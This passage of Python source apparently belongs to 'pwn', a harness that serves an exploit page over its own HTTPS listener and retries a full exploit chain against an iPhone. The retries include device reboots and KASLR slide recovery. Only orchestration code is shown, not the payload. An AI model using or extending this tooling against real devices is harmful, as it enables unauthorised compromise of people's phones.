            if new_handle is None:
                raise last_exc or OSError("rebind: serve_in_thread failed")
            handle = new_handle
            # serve_in_thread/build_tls_context already updated these; keep
            # the module globals explicitly in sync for /status and beacons.
            try:
                srv.PUBLIC_HOST = getattr(cfg, "public_host", None)
                tls_mode = str(getattr(cfg, "tls_mode", "") or "").strip()
                if tls_mode:
                    srv.TLS_MODE = tls_mode
            except Exception:
                pass
            origin = _integrated_origin(cfg, srv)
            new_host = str(getattr(cfg, "public_host", "") or
                           getattr(cfg, "ip", "") or "").strip()
            public_host = str(getattr(cfg, "public_host", "") or "").strip()
            opts.attach_base = origin
            opts.attach_explicit = False
            opts.attach_derive_error = ""
            if public_host:
                opts.attach_derived = True
                opts.attach_expected_host = public_host
            else:
                opts.attach_derived = False
                opts.attach_expected_host = ""
            cfg.attach_server = origin
            cfg.base_url = origin
            sink.emit("SERVER", "REBIND integrated listener after device "
                      "reboot: host %s -> %s origin=%s port=%d (old listener "
                      "stopped, single listener rebound)"
                      % (old_host or "?", new_host or "?", origin,
                         int(getattr(cfg, "port", 0) or 0)), 0)
            sink.emit("SESSION", "REBIND attach_base %s -> %s expected_host=%s"
                      % (old_origin, origin,
                         getattr(opts, "attach_expected_host", "") or "-"), 0)
            return origin

        async def _run():
            stop = asyncio.Event()
            loop = asyncio.get_running_loop()

            def on_signal():
                if not stop.is_set():
                    stop.set()

            for sig in (signal.SIGINT, signal.SIGTERM):
                try:
                    loop.add_signal_handler(sig, on_signal)
                except (NotImplementedError, RuntimeError):
                    pass
            deps = getattr(runner, "deps", None)
            if isinstance(deps, dict):
                deps["stop_event"] = stop
                deps["rebind_fn"] = _rebind
            else:
                try:
                    runner.deps = {"stop_event": stop,
                                   "rebind_fn": _rebind}
                except Exception:
                    pass
            task = asyncio.ensure_future(runner.run())
            waiter = asyncio.ensure_future(stop.wait())
            try:
                done, _pending = await asyncio.wait(
                    {task, waiter}, return_when=asyncio.FIRST_COMPLETED)
                if task in done:
                    try:
                        return task.result()
                    except Exception as exc:
                        sink.emit("ERR", "recovery crashed: %r" % (exc,), 0)
                        return EXIT_ERROR
                if bool(getattr(runner, "holding", False)):
                    try:
                        return await asyncio.wait_for(task, 30.0)
                    except asyncio.CancelledError:
                        return EXIT_OK
                    except asyncio.TimeoutError:
                        task.cancel()
                        return EXIT_OK
                sink.emit("WARN", "interrupted: cancelling recovery, "
                          "releasing lane and closing integrated listener", 0)
                task.cancel()
                try:
                    await asyncio.wait_for(task, 30.0)
                except (asyncio.CancelledError, asyncio.TimeoutError):
                    pass
                except Exception as exc:
                    sink.emit("ERR", "recovery stop error: %r" % (exc,), 0)
                return 130
            finally:
                waiter.cancel()
                for sig in (signal.SIGINT, signal.SIGTERM):
                    try:
                        loop.remove_signal_handler(sig)
                    except Exception:
                        pass

        return asyncio.run(_run())
    finally:
        if handle is not None:
            stopper = getattr(handle, "stop", None)
            if callable(stopper):
                try:
                    stopper()
                except Exception:
                    pass
            sink.emit("SERVER", "integrated server: %s listener on :%d "
                      "closed" % ("http" if getattr(cfg, "http", False)
                                  else "https", cfg.port), 0)
        _remove_recover_pid(cfg, pidfile)


def cmd_recover(fg, argv):
    import pwn_preflight as pf
    p = _base("recover", "autonomous recovery state machine: full-chain-first "
              "(no probeD boot gate) -> HID open -> full chain "
              "with stage/uc1+pe and D/gate evidence tracking -> after 3 "
              "consecutive draw-shaped full-chain misses, reboot the iPhone "
              "and try again (unbounded by default; --no-reroll disables, "
              "positive --reroll-max is an opt-in bound) -> verified "
              "clean_start + explicit same-URL reopen on first-load nofake -> "
              "second-load gates -> hold proof.  With no explicit "
              "--attach-server/W18_BASE_URL it starts its own in-process HTTPS "
              "boringfail listener and runs against it (one process, no "
              "external screen/server); explicit attach stays external; "
              "never probes/reloads a held page")
    _add_gate_opts(p, reroll_default=True)
    p.add_argument("--dry-run", action="store_true",
                   help="read-only health/lock check; no device mutation")
    p.add_argument("--verify-only", action="store_true",
                   help="read-only hold proof check (same as holdcheck; no "
                        "listener needed)")
    ch = p.add_mutually_exclusive_group()
    ch.add_argument("--clear-hold", dest="clear_hold", action="store_true",
                    default=True,
                    help="remove a valid recovery-HOLD-OK.json/.txt hold "
                         "marker (logs epoch) and continue live recovery; "
                         "now the default (kept for compatibility); not "
                         "applied by --dry-run/--verify-only")
    ch.add_argument("--no-clear-hold", dest="clear_hold", action="store_false",
                    help="refuse live recovery when a valid hold marker "
                         "exists instead of clearing it automatically")
    p.add_argument("--no-probe", dest="skip_boot_gate", action="store_true",
                   help="compatibility no-op: recover is always "
                        "full-chain-first (the probeD gate was removed)")
    p.add_argument("--once", action="store_true",
                   help="one pass only (--max-passes 1): with "
                        "--attach-server it exits after HOLD_OK and does not "
                        "keep an auto-recovering hold alive; integrated mode "
                        "still serves the held page until Ctrl-C/loss. Run "
                        "without --once for continuous hold/recovery")
    p.add_argument("--max-passes", type=int, default=None, metavar="N",
                   help="bounded passes (default: unbounded; 0 = unbounded; "
                        "N > 0 = stop after N passes)")
    p.add_argument("--hold-for", "--serve-for", dest="hold_for", type=float,
                   default=0.0, metavar="SECS",
                   help="integrated mode: after HOLD_OK keep serving/holding "
                        "for SECS then exit cleanly (0 = until Ctrl-C)")
    p.add_argument("--levers", "--extra", dest="levers", default=None,
                   help="URL extra levers (default: cfg.extra or canonical "
                        "full-roll base extra)")
    # Timing/test-only knobs stay accepted for compatibility but are hidden
    # from the normal operator help; the documented commands are dry-run,
    # once, and live recover with --attach-server as the explicit override.
    hidden = {
        "--skip-boot-gate", "--skip-health", "--no-pre-open",
        "--pre-open-settle-s", "--poll-s", "--no-pool-s", "--load1-s",
        "--fired-s", "--restore-s", "--early-death-s",
        "--s1built-pool-grace-s", "--no-progress-s", "--pass-timeout-s",
        "--backoff-s", "--boot-check-s", "--active-window-s", "--eval-sock",
        "--d-zero-grace-s", "--d-zero-reloads",
    }
    p.add_argument("--skip-boot-gate", action="store_true",
                   help=argparse.SUPPRESS)
    p.add_argument("--boot-miss-probe-after", type=int, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--geometry-reroll-after", type=int, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--skip-health", action="store_true",
                   help=argparse.SUPPRESS)
    p.add_argument("--no-pre-open", action="store_true",
                   help="diagnostic only: verified clean_start is still "
                        "mandatory (bypass rejected)")
    p.add_argument("--pre-open-settle-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--poll-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--no-pool-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--load1-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--fired-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--restore-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--early-death-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--s1built-pool-grace-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--no-progress-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--pass-timeout-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--backoff-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--boot-check-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--active-window-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--d-zero-grace-s", type=float, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--d-zero-reloads", type=int, default=None,
                   help=argparse.SUPPRESS)
    p.add_argument("--eval", action="store_true",
                   help="also use the read-only eval socket for proof")
    p.add_argument("--eval-sock", default=None, help=argparse.SUPPRESS)
    p.add_argument("--require-eval", action="store_true")
    for act in p._actions:
        if any(opt in hidden for opt in act.option_strings):
            act.help = argparse.SUPPRESS
    ns = p.parse_args(argv)
    cfg = _make_cfg(fg, ns)
    if getattr(cfg, "error", None):
        sys.stderr.write(cfg.error + "\n")
        return EXIT_ERROR
    if ns.verify_only:
        ns.max_passes = 1
    if ns.once and ns.max_passes is None:
        ns.max_passes = 1
    opts = types_simple_ns(ns)
    explicit_base = str(
        ns.attach_server or cfg.attach_server
        or os.environ.get("W18_BASE_URL")
        or os.environ.get("W18_ATTACH_SERVER") or "").strip().rstrip("/")
    if ns.verify_only:
        # Read-only proof check needs no listener/origin and must never derive.
        opts.attach_base = explicit_base
        opts.attach_derived = False
        opts.attach_explicit = bool(explicit_base)
    elif explicit_base:
        # Explicit CLI/env origin always wins; external attach mode, no bind.
        opts.attach_base = explicit_base
        opts.attach_derived = False
        opts.attach_explicit = True
        opts.hold_after_ok = False
    # Bare `./pwn` (the recover command) must tee the same stream the legacy
    # foreground sweep writes to data/logs/pwn-<target>.log (pwn-air.log), so
    # the subagent/operator can read one file instead of the terminal/screen.
    import pwn_stream as _stream
    logfile = None
    sink = None
    stderr_real = sys.stderr
    stdout_real = sys.stdout
    runner = None
    try:
        log_path = getattr(cfg, "log_path", None)
        if log_path:
            try:
                log_cls = getattr(fg, "LogFile", None)
                if log_cls is not None:
                    logfile = log_cls(log_path)
            except OSError as exc:
                sys.stderr.write("pwn: cannot open log %s: %s (continuing "
                                 "on the terminal only)\n"
                                 % (log_path, exc))
        sink = _sink(cfg)
        if logfile is not None:
            try:
                sink.tee = logfile
            except Exception:
                pass
            tee_cls = getattr(fg, "StderrTee", None)
            if tee_cls is not None:
                sys.stderr = tee_cls(stderr_real, logfile)
            proxy_cls = getattr(_stream, "SinkProxy", None)
            if proxy_cls is not None:
                try:
                    sys.stdout = proxy_cls(sink, stdout_real)
                except Exception:
                    pass
            logfile.write("# pwn %s pid=%d argv=%s\n"
                          % (_stream.stamp(), os.getpid(),
                             " ".join(["recover"] + list(argv))))
        if ns.verify_only or explicit_base:
            runner = RecoveryRunner(cfg, sink, opts)
            return asyncio.run(runner.run())
        return _cmd_recover_integrated(fg, cfg, sink, opts, ns)
    finally:
        try:
            sys.stderr = stderr_real
        except Exception:
            pass
        try:
            sys.stdout = stdout_real
        except Exception:
            pass
        if sink is not None:
            if logfile is not None:
                try:
                    sink.emit("END", "stream log: %s" % logfile.path, 0)
                except Exception:
                    pass
            try:
                sink.close()
            except Exception:
                pass
        if logfile is not None:
            try:
                logfile.close()
            except Exception:
                pass

def types_simple_ns(ns):
    """Plain namespace copy (keeps tests/injections simple)."""
    return argparse.Namespace(**vars(ns))


def cmd_kaslr(fg, argv):
    """Run KASLR slide recovery in-process through the pwn sink."""
    import importlib.util
    import pwn_stream as _stream
    path = os.path.join(fg.ROOT, "tools", "overnight_kaslr.py")
    spec = importlib.util.spec_from_file_location("overnight_kaslr_mod", path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    try:
        base = fg.build_parser().parse_args([])
    except Exception:
        base = None
    level = getattr(base, "verbose", None)
    level = 1 if level is None else level
    colour = getattr(base, "color", "auto") or "auto"
    utc = bool(getattr(base, "utc", False))
    sink = _stream.Sink(level=level, colour=colour, utc=utc)
    stdout_real = sys.stdout

    class _LineProxy(object):
        def __init__(self, sk):
            self._sink = sk
            self._buf = ""

        def write(self, text):
            self._buf += text
            while "\n" in self._buf:
                line, self._buf = self._buf.split("\n", 1)
                if line.strip():
                    self._sink.emit("RUN", line, 0)
            return len(text)

        def flush(self):
            if self._buf.strip():
                self._sink.emit("RUN", self._buf, 0)
                self._buf = ""
            try:
                stdout_real.flush()
            except Exception:
                pass

        def isatty(self):
            try:
                return bool(stdout_real.isatty())
            except Exception:
                return False

        def fileno(self):
            return stdout_real.fileno()

    proxy = _LineProxy(sink)
    try:
        sys.stdout = proxy
        try:
            rc = mod.main(list(argv))
        except SystemExit as exc:
            code = exc.code
            if code is None:
                rc = 0
            elif isinstance(code, int):
                rc = code
            else:
                rc = 1
        try:
            proxy.flush()
        except Exception:
            pass
        return int(rc or 0)
    finally:
        try:
            sys.stdout = stdout_real
        except Exception:
            pass
        try:
            sink.close()
        except Exception:
            pass


# ------------------------------------------------------------------ dispatch
HANDLERS = {
    "preflight": cmd_preflight,
    "reroll": cmd_reroll,
    "reboot": cmd_reboot,
    "serve": cmd_serve,
    "go": cmd_go,
    "eval": cmd_eval,
    "defuse": cmd_defuse,
    "hold": cmd_hold,
    "status": cmd_status,
    "recover": cmd_recover,
    "holdcheck": cmd_holdcheck,
    "deploy-check": cmd_deploy_check,
    "kaslr": cmd_kaslr,
}


def main(argv=None, fg=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    if not argv or argv[0] not in HANDLERS:
        sys.stderr.write("pwn: unknown subcommand %r (known: %s)\n"
                         % (argv[0] if argv else "", ", ".join(SUBCOMMANDS)))
        return 2
    if fg is None:
        import pwn_foreground as fg
    return HANDLERS[argv[0]](fg, argv[1:])


if __name__ == "__main__":
    sys.exit(main())
